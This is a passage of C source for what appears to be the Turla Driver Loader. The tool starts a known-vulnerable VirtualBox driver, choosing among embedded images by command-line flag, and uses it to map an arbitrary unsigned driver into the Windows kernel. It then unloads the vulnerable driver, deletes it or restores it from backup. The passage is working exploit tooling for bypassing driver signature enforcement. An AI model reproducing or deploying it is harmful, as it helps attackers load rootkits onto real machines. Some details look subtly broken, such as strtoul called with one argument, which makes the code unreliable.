    //stop driver in any case
    if (scmStopDriver(schSCManager, VBoxDrvSvc))
        msg = TEXT("SCM: Vulnerable driver successfully unloaded");
    else
        msg = TEXT("SCM: Unexpected error while unloading driver");

    cuiPrintText(msg, TRUE);

    //if VBox not installed - remove from scm database and delete file
    if (g_VBoxInstalled == FALSE) {

        if (scmRemoveDriver(schSCManager, VBoxDrvSvc))
            msg = TEXT("SCM: Driver entry removed from registry");
        else
            msg = TEXT("SCM: Error removing driver entry from registry");

        cuiPrintText(msg, TRUE);

        uStr.Buffer = NULL;
        uStr.Length = 0;
        uStr.MaximumLength = 0;
        RtlInitUnicodeString(&uStr, L"\\??\\globalroot\\systemroot\\system32\\drivers\\VBoxDrv.sys");
        InitializeObjectAttributes(&objectAttributes, &uStr, OBJ_CASE_INSENSITIVE, NULL, NULL);
        if (NT_SUCCESS(NtDeleteFile(&objectAttributes)))
            msg = TEXT("Ldr: Driver file removed");
        else
            msg = TEXT("Ldr: Error removing driver file");

        cuiPrintText(msg, TRUE);

    }
    else {
        //VBox software present, restore original driver and exit
        if (supBackupVBoxDrv(TRUE))
            msg = TEXT("Ldr: Original VirtualBox driver restored from backup");
        else
            msg = TEXT("Ldr: Unexpected error while restoring original driver from backup");

        cuiPrintText(msg, TRUE);
    }
    CloseServiceHandle(schSCManager);
}

/*
* TDLProcessCommandLine
*
* Purpose:
*
* Extract target driver from command line and continue with it load.
*
*/
UINT TDLProcessCommandLine(
    _In_ LPWSTR lpCommandLine
)
{
    UINT retVal = (UINT)-1;
    ULONG c, uEmbeddedImage = TDL_IMG_316;
    WCHAR szInputFile[MAX_PATH + 1];
    WCHAR szVBoxDrvFile[MAX_PATH + 1];
    WCHAR szIOCParam[64];
    WCHAR text[256];

    c = 0;
    RtlSecureZeroMemory(szInputFile, sizeof(szInputFile));
    GetCommandLineParam(lpCommandLine, 1, (LPWSTR)&szInputFile, MAX_PATH, &c);
    if (c == 0) {
        cuiPrintText(T_LOADERUSAGE, FALSE);
        return retVal;
    }

    //
    //optional 2nd parameter: image selector flag or VBoxDrv image file
    //-316 = embedded VBoxDrv 3.1.6 (default), -162 = original 1.6.x,
    //-22x = 2.1.x-era apt control, anything else = external image path
    //
    RtlSecureZeroMemory(szVBoxDrvFile, sizeof(szVBoxDrvFile));
    GetCommandLineParam(lpCommandLine, 2, (LPWSTR)&szVBoxDrvFile, MAX_PATH, &c);
    if (c != 0 && szVBoxDrvFile[0] != 0 &&
        (szVBoxDrvFile[0] == TEXT('-') || szVBoxDrvFile[0] == TEXT('/')))
    {
        LPWSTR szSelector = &szVBoxDrvFile[1];
        if (_strcmpi(szSelector, TEXT("316")) == 0) {
            uEmbeddedImage = TDL_IMG_316;
        }
        else if (_strcmpi(szSelector, TEXT("162")) == 0) {
            uEmbeddedImage = TDL_IMG_162;
        }
        else if (_strcmpi(szSelector, TEXT("22x")) == 0) {
            uEmbeddedImage = TDL_IMG_22X;
        }
        else {
            cuiPrintText(TEXT("Ldr: Unknown VBoxDrv image selector, use -316, -162 or -22x"), TRUE);
            cuiPrintText(T_LOADERUSAGE, FALSE);
            return retVal;
        }
        szVBoxDrvFile[0] = 0;
    }

    RtlSecureZeroMemory(szIOCParam, sizeof(szIOCParam));
    GetCommandLineParam(lpCommandLine, 3, (LPWSTR)&szIOCParam,
        sizeof(szIOCParam) / sizeof(WCHAR), &c);
    if (c != 0 && szIOCParam[0] != 0) {
        ULONG uIOC = strtoul(szIOCParam);
        if (uIOC != 0) {
            g_u32ReqVersion = g_u32MinVersion = uIOC;
            g_fIOCForced = TRUE;
            _strcpy(text, TEXT("Ldr: IOC version forced to 0x"));
            u64tohex(g_u32MinVersion, _strend(text));
            cuiPrintText(text, TRUE);
        }
    }

    if (uEmbeddedImage == TDL_IMG_162 && g_fIOCForced == FALSE && g_u32MinVersion == 0) {
        g_u32ReqVersion = 0;
        g_u32MinVersion = SUPDRV_IOC_VERSION_1_6;
        _strcpy(text, TEXT("Ldr: -162 selected, cookie handshake seeded with Min=0x"));
        u64tohex(g_u32MinVersion, _strend(text));
        cuiPrintText(text, TRUE);
    }

    if (PathFileExists(szInputFile)) {
        g_hVBox = TDLStartVulnerableDriver((szVBoxDrvFile[0] != 0) ? szVBoxDrvFile : NULL,
            uEmbeddedImage);
        if (g_hVBox != INVALID_HANDLE_VALUE) {
            retVal = TDLMapDriver(szInputFile);
            TDLStopVulnerableDriver();
        }
    }
    else {
        cuiPrintText(TEXT("Ldr: Input file not found"), FALSE);
    }
    return retVal;
}

/*
* TDLMain
*
* Purpose:
*
* Loader main.
*
*/
void TDLMain()
{

    UINT uResult = 0;
    LONG x;
    OSVERSIONINFO osv;
    WCHAR text[256];

    do {

        g_hInstance = GetModuleHandle(NULL);

        cuiInitialize(FALSE, NULL);

        cuiPrintText(T_LOADERTITLE, TRUE);
        cuiPrintText(T_LOADERINTRO, TRUE);

        x = InterlockedIncrement((PLONG)&g_lApplicationInstances);
        if (x > 1) {
            cuiPrintText(T_LOADERRUN, FALSE);
            uResult = (UINT)-1;
            break;
        }

        //check version first
        RtlSecureZeroMemory(&osv, sizeof(osv));
        osv.dwOSVersionInfoSize = sizeof(osv);
        RtlGetVersion((PRTL_OSVERSIONINFOW)&osv);
        if (osv.dwMajorVersion < 6) {
            cuiPrintText(T_LOADERUNSUP, FALSE);
            uResult = (UINT)-1;
            break;
        }

        g_NtBuildNumber = osv.dwBuildNumber;

        _strcpy(text, TEXT("Ldr: Windows v"));
        ultostr(osv.dwMajorVersion, _strend(text));
        _strcat(text, TEXT("."));
        ultostr(osv.dwMinorVersion, _strend(text));
        _strcat(text, TEXT(" build "));
        ultostr(osv.dwBuildNumber, _strend(text));
        cuiPrintText(text, TRUE);

        //
        // If VirtualBox installed on the same machine warn user,
        // however this is unnecessary can lead to any conflicts.
        //
        g_VBoxInstalled = supVBoxInstalled();
        if (g_VBoxInstalled) {
            cuiPrintText(T_VBOXDETECT, TRUE);
        }

        uResult = TDLProcessCommandLine(GetCommandLine());

    } while (FALSE);

    InterlockedDecrement((PLONG)&g_lApplicationInstances);
    ExitProcess(uResult);
}
